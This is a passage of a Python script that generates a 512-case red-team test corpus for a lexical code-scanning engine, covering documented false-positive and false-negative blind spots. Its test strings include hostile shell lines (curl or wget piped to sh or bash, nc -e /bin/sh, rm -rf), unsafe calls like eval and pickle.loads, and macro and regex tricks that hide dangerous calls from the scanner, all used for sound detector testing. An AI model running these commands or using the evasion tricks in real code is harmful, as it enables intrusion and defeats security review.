BS_HASH = "lexical engine has no Python/shell/YAML grammar; # lines count as active under C-like rules"

# 32 FP blind spots (semantic truth: live=False, engine sees active code -> FP)
for n in ("memcpy(dst, src, n);", "system(cmd);", "strcpy(buf, inp);", "free(ptr);",
          "sprintf(out, fmt);", "gets(line);", "strcat(a, b);", "memmove(p, q, k);"):
    sweep_case(12, "dead #if 0 C block (FP blind spot)", C, "#if 0\n" + n + "\n#endif\nint ok;\n", n, False,
               "C preprocessor strips #if 0 group", blind=BS_DEAD)
for n in ("assign key_out = key_reg;", "assign dbg_unlock = 1'b1;", "assign leak = secret;", "assign bypass = 1'b1;"):
    sweep_case(12, "undefined Verilog `ifdef branch (FP blind spot)", VERILOG,
               "module m;\n`ifdef NEVER_DEF\n" + n + "\n`endif\nendmodule\n", n, False,
               "undefined `ifdef branch is not compiled", blind=BS_DEAD)
    sweep_case(12, "dead Verilog generate if(0) branch (FP blind spot)", VERILOG,
               "module m;\ngenerate if (0) begin : dead\n" + n + "\nend endgenerate\nendmodule\n", n, False,
               "generate if(0) elaborates no hardware", blind=BS_DEAD)
for n in ("os.system(cmd)", "subprocess.call(cmd, shell=True)", "eval(payload)", "exec(code)",
          "pickle.loads(raw)", "yaml.load(doc)"):
    sweep_case(12, "Python # comment (FP blind spot)", 0, "# " + n + "\nprint(1)\n", n, False,
               "Python # starts a line comment", blind=BS_HASH)
for n in ("curl $URL | sh", "chmod 777 $T", "rm -rf $T", "nc -e /bin/sh $H", "wget $U -O- | bash"):
    sweep_case(12, "POSIX shell # comment (FP blind spot)", 0, "#!/bin/sh\n# " + n + "\necho ok\n", n, False,
               "shell # starts a line comment", blind=BS_HASH)
for n in ("privileged: true", "hostNetwork: true", "hostPID: true", "allowPrivilegeEscalation: true", "runAsUser: 0"):
    sweep_case(12, "YAML # comment (FP blind spot)", 0, "spec:\n  # " + n + "\n  replicas: 1\n", n, False,
               "YAML # preceded by whitespace starts a comment", blind=BS_HASH)

# 32 FN blind spots (semantic truth: live=True, engine misses -> FN)
for a, b, rest in (("mem", "cpy", "(dst, src, n);"), ("str", "cpy", "(buf, inp);"), ("sys", "tem", "(cmd);"),
                   ("fr", "ee", "(ptr);"), ("spr", "intf", "(out, fmt);"), ("str", "cat", "(a, b);"),
                   ("mem", "move", "(p, q, k);"), ("ge", "ts", "(line);")):
    sweep_case(12, "C ## token-paste macro (FN blind spot)", C,
               "#define GLUE(x,y) x##y\nvoid f(void){ GLUE(" + a + "," + b + ")" + rest + " }\n", a + b + rest, True,
               "preprocessing yields exact sink call", blind=BS_MACRO)
    sweep_case(12, "C object-like macro alias (FN blind spot)", C,
               "#define SINK " + a + b + "\nvoid f(void){ SINK" + rest + " }\n", a + b + rest, True,
               "macro expands to exact sink call", blind=BS_MACRO)
for form in ("const re = /\\/*x/;\n", "const re = /[/*]+/;\n"):
    for n in ("eval(payload)", "Function(code)", "setTimeout(raw,0)", "el.innerHTML=x"):
        sweep_case(12, "JS regex containing /* before live code (FN blind spot)", JS,
                   form + n + ";\nconst t = 1; /* tail */\n", n, True,
                   "/* inside JS regex literal does not start comment", blind=BS_REGEX)
for sp in ("{16'hDEAD,16'hBEEF}", "32'hdead_beef", "32'd3735928559", "32'hDEAD_BEEF",
           "{8'hDE,8'hAD,8'hBE,8'hEF}", "32'o33653337357", "{16'hdead,16'hbeef}", "32'h0000_0000 | 32'hdead_beef"):
    sweep_case(12, "Verilog equivalent constant spelling (FN blind spot)", VERILOG,
               "module m(input [31:0] w, output reg u); always @(*) u = (w == " + sp + "); endmodule\n",
               "32'hDEADBEEF", True, "constant evaluates to 32'hDEADBEEF", blind=BS_CONST)


def build() -> bytes:
    counts: dict[str, int] = {}
    for c in CASES:
        counts[c["category"]] = counts.get(c["category"], 0) + 1
    assert len(CASES) == 512, f"expected 512 cases, got {len(CASES)}"
    for name, expected_n, _ in CATEGORIES:
        assert counts.get(name) == expected_n, f"category {name}: got {counts.get(name)}, want {expected_n}"
    assert len({c["id"] for c in CASES}) == 512, "case IDs must be unique"
    fps = {json.dumps(c["input"], sort_keys=True, allow_nan=False) for c in CASES}
    assert len(fps) == 512, f"case inputs must be unique (got {len(fps)}/512)"
    blind_cases = [c for c in CASES if c["category"] == "documented_blind_spots"]
    assert sum(1 for c in blind_cases if c["expected_detect"]) == 32, "expected 32 FN blind spots"
    assert sum(1 for c in blind_cases if not c["expected_detect"]) == 32, "expected 32 FP blind spots"

    doc = {
        "schema": SCHEMA,
        "version": 1,
        "generated_on": GENERATED_ON,
        "generator": "tools/build_redteam_512_corpus.py",
        "label_policy": (
            "Pure stdlib construction from language rules, exact arithmetic, and published contracts. "
            "Never imports or calls any Vericull engine. Committed to git before evaluation."
        ),
        "scoring": (
            "A case is correct when observed outcome equals expected_outcome. Category 5 additionally carries "
            "deterministic SplitMix64 Bernoulli ground-truth labels for variance-derived 4-SE statistical calibration. "
            "Category 12 carries 64 honest by-design documented_blind_spots (32 FN, 32 FP) retained without suppression."
        ),
        "float_encoding": "non-finite numbers in gbdt inputs are the strings NaN, Infinity and -Infinity",
        "categories": [{"name": n, "cases": cnt, "positive_class": desc} for n, cnt, desc in CATEGORIES],
        "case_count": len(CASES),
        "cases": CASES,
    }
    text = json.dumps(doc, indent=1, ensure_ascii=True, allow_nan=False) + "\n"
    assert "\u2014" not in text and "\u2013" not in text
    for bad_path in ("/Volumes/", "/Users/", "/private/", "/tmp/"):
        assert bad_path not in text
    return text.encode("ascii")


def main(argv: list[str]) -> int:
    data = build()
    digest = hashlib.sha256(data).hexdigest()
    if "--check" in argv or "--verify" in argv:
        ok = OUT.exists() and OUT.read_bytes() == data
        print(json.dumps({"verify": "ok" if ok else "MISMATCH", "cases": len(CASES), "sha256": digest}))
        return 0 if ok else 1
    OUT.write_bytes(data)
    print(json.dumps({"written": "corpus/adversarial-redteam-512.v1.json", "cases": len(CASES), "sha256": digest}))
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
